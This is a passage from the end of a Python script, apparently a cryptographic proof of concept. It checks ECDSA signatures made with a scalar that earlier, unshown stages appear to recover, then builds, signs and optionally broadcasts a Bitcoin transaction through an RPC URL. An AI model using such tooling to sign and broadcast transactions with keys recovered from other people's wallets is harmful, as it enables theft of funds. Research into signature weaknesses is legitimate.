        ok = ecdsa_verify(Qpt, digest, sig.r, sig.s)
        all_ok &= ok
        say("  msg%02d z=%s" % (i, digest.hex()[:24] + "..."))
        say("    sig r=%064x" % sig.r)
        say("    sig s=%064x  lowS=%s grind_c=%d" %
            (sig.s, sig.s <= N // 2, sig.c))
        say("    ecdsa_verify(Q, z, r, s) = %s" %
            ("PASS" if ok else "FAIL"))
    if not all_ok:
        raise SystemExit("arbitrary-digest signing failed")
    say("  arbitrary signing/verification: ALL PASS (%d/%d)" %
        (a.n_signs, a.n_signs))

    raw_hex = None
    txinfo = None
    say("")
    say("=" * 70)
    say("STAGE 4  Bitcoin transaction (P2PKH / P2WPKH, SIGHASH_ALL)")
    say("=" * 70)
    if a.tx_spec:
        with open(a.tx_spec, "r", encoding="utf-8") as f:
            spec = json.load(f)
        txinfo = build_and_sign_tx(spec, d_scalar, Qpt)
        raw_hex = txinfo["raw_hex"]
        say("  tx-spec      %s" % a.tx_spec)
    elif a.demo_tx:
        spec = demo_spec(Qpt, a.demo_tx)
        txinfo = build_and_sign_tx(spec, d_scalar, Qpt)
        raw_hex = txinfo["raw_hex"]
        say("  demo tx      %s (dummy prevout, structurally valid signed tx)"
            % a.demo_tx)
    else:
        say("  (no --tx-spec / --demo-tx; skipping transaction assembly)")

    if txinfo is not None:
        comp, uncomp = pubkey_forms(Qpt)
        say("  pubkey       %s" % comp.hex())
        say("  P2PKH addr   %s" % p2pkh_address(comp))
        say("  P2WPKH addr  %s" % p2wpkh_address(comp))
        say("  inputs       %d   outputs %d   witness=%s" %
            (len(txinfo["signatures"]),
             len(spec.get("outputs", [])), txinfo["has_witness"]))
        for s in txinfo["signatures"]:
            say("    in%d %-6s lowS=%s grind_c=%d sighash=%s..." %
                (s["i"], s["kind"], s["low_s"], s["grind_c"],
                 s["digest"][:16]))
            say("      der=%s" % s["der_hex"])
        if any(not s["low_s"] for s in txinfo["signatures"]):
            say("  WARNING: high-S signature (relay policy may reject)")
        say("  raw tx       %s" % raw_hex)
        say("  txid         %s" % txinfo["txid"])
        say("  wtxid        %s" % txinfo["wtxid"])
        say("  size         %d bytes" % len(txinfo["raw"]))
        if a.out_tx:
            with open(a.out_tx, "w", encoding="utf-8") as f:
                f.write(raw_hex + "\n")
            say("  wrote raw tx -> %s" % a.out_tx)
    else:
        comp, _ = pubkey_forms(Qpt)
        say("  pubkey       %s" % comp.hex())
        say("  P2PKH addr   %s" % p2pkh_address(comp))
        say("  P2WPKH addr  %s" % p2wpkh_address(comp))

    if a.broadcast_url:
        if raw_hex is None:
            raise SystemExit("--broadcast-url needs --tx-spec or --demo-tx")
        say("")
        say("=" * 70)
        say("STAGE 5  broadcast")
        say("=" * 70)
        code, body = broadcast(raw_hex, a.broadcast_url, a.rpc_user,
                               a.rpc_pass)
        say("  url=%s -> http=%s body=%s" % (a.broadcast_url, code, body))
        if code is None or not (200 <= int(code) < 300):
            return 1

    say("")
    say("DONE  total %.1fs" % (time.time() - t_rec))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
